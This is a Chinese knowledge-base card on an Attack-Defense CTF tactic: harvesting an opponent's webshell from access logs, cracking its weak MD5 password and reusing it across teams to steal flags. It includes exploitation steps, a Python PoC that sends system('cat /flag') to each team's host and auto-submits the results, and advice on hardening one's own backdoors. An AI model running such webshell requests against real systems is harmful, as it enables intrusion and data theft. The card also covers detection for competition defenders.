---
id: ctf-web-awd-harvest-reuse-opponent-webshell
title: AWD 从访问日志收割对手的不死马：弱 MD5 反查口令后批量跨队复用偷 flag
type: scenario
domain: ctf
path: ctf/web
technique: awd-harvest-reuse-opponent-webshell
tags:
- ctf
- awd
- webshell
- log-analysis
- md5
- reuse
- batch
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:52:26+08:00'
  notes: 已对照原文核对：从己方靶机流量日志发现他队同构不死马、还原路径与参数、MD5 反查口令后按队伍列表批量请求并自动提交的流程与原文一致；卡片 PoC 已用占位符替换真实 IP 与口令；原文未标注版本。
url: /docs/ctf/web/ctf-web-awd-harvest-reuse-opponent-webshell/
draft: false
kb_aliases:
- 白嫖别人的马
- 日志收割 webshell
- 复用对手后门
- MD5 反查口令
- 批量连马
- 同构马复用
---

## 一句话结论

AWD 中在自己靶机的 `access.log`/流量日志里能看到其他队伍打进来的请求；若对手批量种下带 MD5 口令门禁的不死马且口令较弱，可从日志还原马的路径与参数、反查 MD5 得到明文，再用脚本按队伍 IP/端口批量请求 `?pass=...&code=system('cat /flag')`，批量收割各队 flag 并自动提交平台。

## 原理

- **同构镜像让马可复用**：AWD 各队靶机通常是同一镜像，对手种到你这台的马与其种到其他队的马在路径、参数名、口令上完全一致；一旦还原连接方式，就能反过来打所有队。
- **访问日志暴露连接方式**：`access.log` 记录请求行、参数、UA 与来源 IP；对手的 `pass=...&code=...` 请求直接暴露马的文件路径、参数名和口令（或 MD5 校验逻辑）。
- **弱 MD5 可反查**：马文件里只存 `md5($_REQUEST['pass'])` 的 hash，若口令是常见短语/弱口令，可通过彩虹表或在线反查站点还原明文；强随机口令则难以还原。
- **批量脚本放大收益**：把马 URL 模板按队伍 IP/端口列表格式化，循环请求并解析响应中的 flag，再调用平台 API 自动提交；每轮比赛可白嫖多队分数。
- **为什么成立**：AWD 网络互通、各队镜像同构、对手的马往往未加 UA/IP 门禁；发现并复用他人后门的成本远低于自己挖洞种马。

## 触发条件

- 可读取己方靶机的 `access.log` 或流量日志；
- 对手的马为同构批量投放，且口令弱或未加 UA/IP 门禁；
- 马的路径/参数可从日志或文件内容还原；
- 比赛网络允许跨队访问（AWD 常见）。

## 利用步骤

1. 在 `access.log` 中发现其他队伍的请求，提取马路径、参数名（如 `pass`/`code`/`sys`）与来源 IP。
2. 读取该马文件，确认校验逻辑与 `md5(...)` 的 hash 值。
3. 用彩虹表/在线反查还原 hash 对应的明文口令（弱口令通常可破）。
4. 编写脚本：按队伍 IP/端口列表格式化马 URL，带 `pass=<明文>&code=system('cat /flag');` 批量请求，解析响应中的 flag。
5. 调用比赛平台的提交 API 自动交 flag；注意控制频率，避免触发平台/靶机的限流或告警。

## PoC

```python
import requests

TEAMS = ["10.0.0.2", "10.0.0.3"]   # 队伍靶机列表（占位）
PORT = 80
SHELL_PATH = "/login/index.php"     # 从日志还原的马路径（占位）
PASS = "<反查得到的明文口令>"

def submit(flag):
    # 平台提交接口（占位）
    requests.post("http://platform.example/commit/flag",
                  json={"flag": flag, "token": "<token>"})

for host in TEAMS:
    url = f"http://{host}:{PORT}{SHELL_PATH}?pass={PASS}&code=system('cat /flag');"
    try:
        r = requests.get(url, timeout=3)
        if "flag" in r.text:
            submit(r.text.strip()[:38])
    except Exception:
        pass
```

## 变体与关联

- 防复用门禁（MD5 + UA + IP 白名单）：见 [[ctf-web-awd-webshell-md5-ua-ip-reuse-gate]]。
- 同构靶机固定密钥/无状态载荷的批量重放：见 [[ctf-web-awd-shared-secret-batch-replay]]。
- 从访问日志还原攻击链与工具指纹：见 [[defense-forensics-access-log-attack-chain-tool-ua]]。
- 批量种马与全站感染：见 [[ctf-web-awd-php-webroot-mass-infect-md5-backdoor]]。

## 检测与防御

- 给自己的马加 MD5 + User-Agent + IP 白名单三重门禁，且口令使用强随机值（避免被反查）；不同比赛/不同轮次更换口令。
- 不在多个靶机复用同一份马；发现自己的马被他人复用后立即下线并更换。
- 监控靶机出站请求：短时间内向多个队伍 IP 的同一路径发起请求是批量复用特征。
- 比赛平台侧对同一 flag 的重复提交、跨队高频访问做告警。
